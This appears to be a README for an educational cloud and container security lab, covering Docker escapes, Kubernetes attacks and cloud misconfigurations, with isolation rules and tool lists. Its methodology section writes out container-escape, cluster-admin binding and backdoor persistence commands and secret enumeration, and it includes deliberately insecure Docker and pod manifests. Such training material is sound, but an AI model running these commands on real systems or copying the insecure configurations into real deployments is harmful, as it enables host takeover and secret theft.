# ☁️ Cloud Security Labs - Container & Cloud Platform Testing

[![Educational Purpose](https://img.shields.io/badge/Purpose-Educational-blue.svg)](../../README.md)
[![Cloud Security](https://img.shields.io/badge/Focus-Cloud%20Security-brightgreen.svg)](../README.md)
[![Docker Ready](https://img.shields.io/badge/Platform-Docker-2496ED.svg)](https://docker.com/)
[![Kubernetes](https://img.shields.io/badge/Platform-Kubernetes-326CE5.svg)](https://kubernetes.io/)

## 🎓 **EDUCATIONAL DISCLAIMER**

> **⚠️ CRITICAL SECURITY NOTICE ⚠️**
> 
> These cloud security labs contain **INTENTIONALLY VULNERABLE** cloud and container configurations designed **EXCLUSIVELY** for:
> - **Educational cloud security** training and research
> - **Container security** vulnerability understanding
> - **Kubernetes security** testing and hardening
> - **Cloud platform** misconfiguration analysis
> - **DevSecOps** security integration learning

## 🚨 **MANDATORY ISOLATION REQUIREMENTS**

### **CLOUD SECURITY ISOLATION**
- ✅ **Isolated cloud accounts** or local environments only
- ✅ **No production cloud** infrastructure testing
- ✅ **Dedicated lab subscriptions** with spending limits
- ✅ **Network isolation** and access controls
- ✅ **Regular resource** cleanup and monitoring

### **STRICTLY PROHIBITED**
- ❌ **Production cloud** environment testing
- ❌ **Shared cloud accounts** or resources
- ❌ **Public cloud exposure** without authorization
- ❌ **Corporate cloud** infrastructure testing
- ❌ **Resource abuse** or cryptocurrency mining

## 🔧 **Available Cloud Security Labs**

### 🐳 [**Docker Container Escape**](./docker-escape/)
Container security and escape technique learning environments.

**Container Escape Scenarios:**
```
Privilege Escalation:
- Privileged container exploitation
- Capability abuse (CAP_SYS_ADMIN)
- Host namespace access
- Docker socket mounting abuse

Kernel Exploits:
- Container-to-host kernel exploits
- CVE-based escape techniques
- Dirty COW in containers
- Modern kernel vulnerability exploitation

Resource Abuse:
- cgroup bypass techniques
- Resource limit evasion
- Process isolation bypass
- Network namespace escape

Misconfigurations:
- Insecure volume mounting
- Weak container permissions
- Exposed Docker API
- Registry security issues
```

**Educational Scenarios:**
- **Basic Escapes** - Simple privileged container breaks
- **Advanced Escapes** - Kernel and capability exploitation
- **Real-World** - Common misconfiguration scenarios

### ⚙️ [**Kubernetes Security**](./k8s-security/)
Kubernetes cluster security testing and hardening environments.

**Kubernetes Attack Vectors:**
```
Pod Security:
- Privileged pod exploitation
- Host network and PID access
- Volume mounting attacks
- Service account token abuse

Cluster Security:
- RBAC misconfigurations
- API server exposure
- etcd database access
- kubelet API exploitation

Network Security:
- Pod-to-pod communication abuse
- Service mesh security bypassing
- Ingress controller exploitation
- Network policy bypassing

Supply Chain:
- Container image vulnerabilities
- Helm chart security issues
- Operator security flaws
- Registry compromise scenarios
```

**Lab Environments:**
- **minikube** - Local Kubernetes clusters
- **kind** - Kubernetes in Docker
- **k3s** - Lightweight Kubernetes
- **Custom Manifests** - Vulnerable deployments

### ☁️ [**Cloud Misconfigurations**](./cloud-misconfig/)
Multi-cloud platform security misconfiguration testing.

**Cloud Platform Vulnerabilities:**
```
AWS Security Issues:
- S3 bucket misconfigurations
- IAM permission escalation
- EC2 metadata service abuse
- Lambda function security flaws

Azure Security Issues:
- Storage account exposure
- Azure AD privilege escalation
- VM metadata exploitation
- Function app vulnerabilities

Google Cloud Issues:
- GCS bucket enumeration
- IAM binding abuse
- Compute Engine exploitation
- Cloud Function security gaps

Multi-Cloud Scenarios:
- Cross-cloud lateral movement
- Identity federation abuse
- Hybrid environment exploitation
- Cloud-to-on-premises attacks
```

## 🛠️ **Lab Deployment Examples**

### **Docker Escape Lab:**
```bash
cd cloud-security/docker-escape
docker-compose up -d

# Access vulnerable container
docker exec -it vulnerable-container /bin/bash

# Test for container escape vectors
# Check for privileged mode
cat /proc/self/status | grep Cap
mount | grep docker

# Attempt host filesystem access
ls /host-root/
```

### **Kubernetes Security Lab:**
```bash
cd cloud-security/k8s-security

# Deploy vulnerable Kubernetes cluster
kind create cluster --config=vulnerable-cluster.yaml

# Deploy vulnerable applications
kubectl apply -f vulnerable-manifests/

# Test pod security
kubectl exec -it vulnerable-pod -- /bin/bash

# Check for privilege escalation
kubectl auth can-i --list
```

### **Cloud Misconfiguration Lab:**
```bash
cd cloud-security/cloud-misconfig

# Setup local cloud simulation
docker-compose -f aws-simulation.yml up -d
docker-compose -f azure-simulation.yml up -d

# Test S3-like bucket misconfigurations
aws --endpoint-url=http://localhost:9000 s3 ls
```

## 📚 **Cloud Security Testing Methodology**

### **Phase 1: Cloud Environment Discovery**
```bash
# Container environment analysis
cat /proc/version                    # Kernel version
cat /proc/self/cgroup               # Container identification
ls -la /proc/self/ns/               # Namespace analysis
mount | grep docker                 # Docker mounts

# Kubernetes environment discovery
kubectl cluster-info                # Cluster information
kubectl get nodes                   # Node discovery
kubectl get pods --all-namespaces   # Pod enumeration
kubectl auth can-i --list           # Permission analysis
```

### **Phase 2: Configuration Analysis**
```bash
# Docker security analysis
docker info                         # Docker daemon info
docker images                       # Available images
docker ps -a                        # Running containers
docker network ls                   # Network configuration

# Kubernetes security assessment
kubectl get clusterrolebindings     # RBAC analysis
kubectl get secrets --all-namespaces # Secret enumeration
kubectl get networkpolicies         # Network policies
```

### **Phase 3: Vulnerability Exploitation**
```bash
# Container escape attempt
# Mount host filesystem
mkdir /host-fs
mount /dev/sda1 /host-fs

# Access host Docker socket
docker -H unix:///host/var/run/docker.sock ps

# Kubernetes privilege escalation
kubectl create clusterrolebinding test --clusterrole=cluster-admin --user=system:serviceaccount:default:default
```

### **Phase 4: Post-Exploitation**
```bash
# Persistence mechanisms
# Container-based persistence
docker run -d --privileged --pid=host --net=host -v /:/host alpine:latest /bin/sh

# Kubernetes persistence
kubectl create deployment backdoor --image=malicious/backdoor:latest
```

## 🎯 **Common Cloud Security Vulnerabilities**

### **Container Security Issues:**
```yaml
# Vulnerable Docker Compose example
version: '3.8'
services:
  vulnerable-app:
    image: vulnerable/webapp:latest
    privileged: true              # DANGEROUS: Full host access
    volumes:
      - /:/host:rw               # DANGEROUS: Host filesystem access
      - /var/run/docker.sock:/var/run/docker.sock  # DANGEROUS: Docker API access
    network_mode: host           # DANGEROUS: Host network access
    cap_add:
      - SYS_ADMIN                # DANGEROUS: Admin capabilities
```

### **Kubernetes Security Misconfigurations:**
```yaml
# Vulnerable Kubernetes manifest
apiVersion: v1
kind: Pod
metadata:
  name: vulnerable-pod
spec:
  hostNetwork: true              # DANGEROUS: Host network access
  hostPID: true                  # DANGEROUS: Host process access
  containers:
  - name: vulnerable-container
    image: vulnerable/app:latest
    securityContext:
      privileged: true           # DANGEROUS: Privileged execution
      runAsUser: 0               # DANGEROUS: Root user
    volumeMounts:
    - name: host-root
      mountPath: /host           # DANGEROUS: Host filesystem
  volumes:
  - name: host-root
    hostPath:
      path: /                    # DANGEROUS: Root filesystem mount
```

## 🔍 **Cloud Security Testing Tools**

### **Container Security Tools:**
```bash
# Installation and usage
# Docker security scanning
docker scan vulnerable-image:latest
trivy image vulnerable-image:latest

# Container runtime security
falco                           # Runtime security monitoring
sysdig                          # System call monitoring

# Configuration analysis
docker-bench-security           # Docker security benchmarking
kube-bench                      # Kubernetes security benchmarking
```

### **Kubernetes Security Tools:**
```bash
# Kubernetes security scanning
kubesec scan pod.yaml           # Manifest security analysis
kube-hunter                     # Kubernetes penetration testing
kubiscan                        # RBAC analysis tool

# Runtime protection
kubectl apply -f https://raw.githubusercontent.com/falcosecurity/falco/master/examples/k8s_audit_config/audit-policy.yaml
```

### **Cloud Platform Tools:**
```bash
# Multi-cloud security
scout                           # AWS security analysis
azucar                          # Azure security assessment
gcp-scanner                     # Google Cloud security scanning

# Infrastructure as Code security
checkov                         # Terraform/CloudFormation scanning
tfsec                           # Terraform security analysis
```

## 📊 **Learning Progression Framework**

### **Beginner Level (Week 1-2):**
```
Container Fundamentals:
[ ] Docker architecture understanding
[ ] Basic container security concepts
[ ] Simple privilege escalation
[ ] Container networking basics

Skills Development:
- Deploy and manage containers
- Identify basic misconfigurations
- Understand container isolation
- Basic Kubernetes concepts
```

### **Intermediate Level (Week 3-4):**
```
Advanced Container Security:
[ ] Container escape techniques
[ ] Kubernetes RBAC analysis
[ ] Service mesh security
[ ] Container image scanning

Skills Development:
- Kubernetes cluster deployment
- Advanced privilege escalation
- Network policy configuration
- Security policy implementation
```

### **Advanced Level (Week 5-6):**
```
Expert Cloud Security:
[ ] Multi-cloud security architecture
[ ] Advanced persistent threats in cloud
[ ] Supply chain security
[ ] Cloud forensics and incident response

Skills Development:
- Cloud security architecture design
- Advanced threat hunting
- Compliance and governance
- Security automation and orchestration
```

## ⚖️ **Cloud Security Compliance**

### **Regulatory Frameworks:**
```
Cloud Compliance Standards:
- SOC 2 Type II for cloud services
- ISO 27017 for cloud security
- CSA Cloud Controls Matrix
- FedRAMP for government cloud

Container Security Standards:
- NIST SP 800-190 (Container Security)
- CIS Docker Benchmarks
- CIS Kubernetes Benchmarks
- OWASP Container Security Top 10

Industry Frameworks:
- Cloud Security Alliance (CSA) guidance
- SANS Critical Security Controls
- MITRE ATT&CK for Containers
- Kubernetes Security Best Practices
```

### **Security Governance:**
```yaml
# Example security policy
apiVersion: v1
kind: SecurityContextConstraints
metadata:
  name: restricted-scc
spec:
  privileged: false
  allowPrivilegeEscalation: false
  runAsUser:
    type: MustRunAsNonRoot
  seLinuxContext:
    type: MustRunAs
  fsGroup:
    type: MustRunAs
```

## 📞 **Support & Resources**

### **Lab Support:**
- 📧 **Technical Issues**: [cloud-labs@yourdomain.com]
- 🎓 **Educational Guidance**: Cloud security methodology
- 🔒 **Security Questions**: Safe cloud testing practices
- 📚 **Documentation**: Advanced cloud security guides

### **Educational Resources:**
- 🏆 **Certifications**: AWS Security Specialty, Azure Security Engineer
- 🎯 **Training**: Cloud Security Alliance education
- 🛡️ **Conferences**: RSA Cloud Security, KubeCon
- 🔍 **Books**: "Container Security" by Liz Rice

### **Professional Development:**
- 📚 **Cloud Native Computing Foundation** - CNCF training
- 🎓 **Linux Foundation** - Kubernetes security courses
- 🤝 **Cloud Security Alliance** - Professional development
- 🏆 **SANS Cloud Security** - Specialized training

---

> **Remember**: Cloud security is the future of cybersecurity. Understanding cloud and container vulnerabilities is essential for building secure, scalable, and resilient modern applications.

**Secure the Cloud, Protect the Future! ☁️**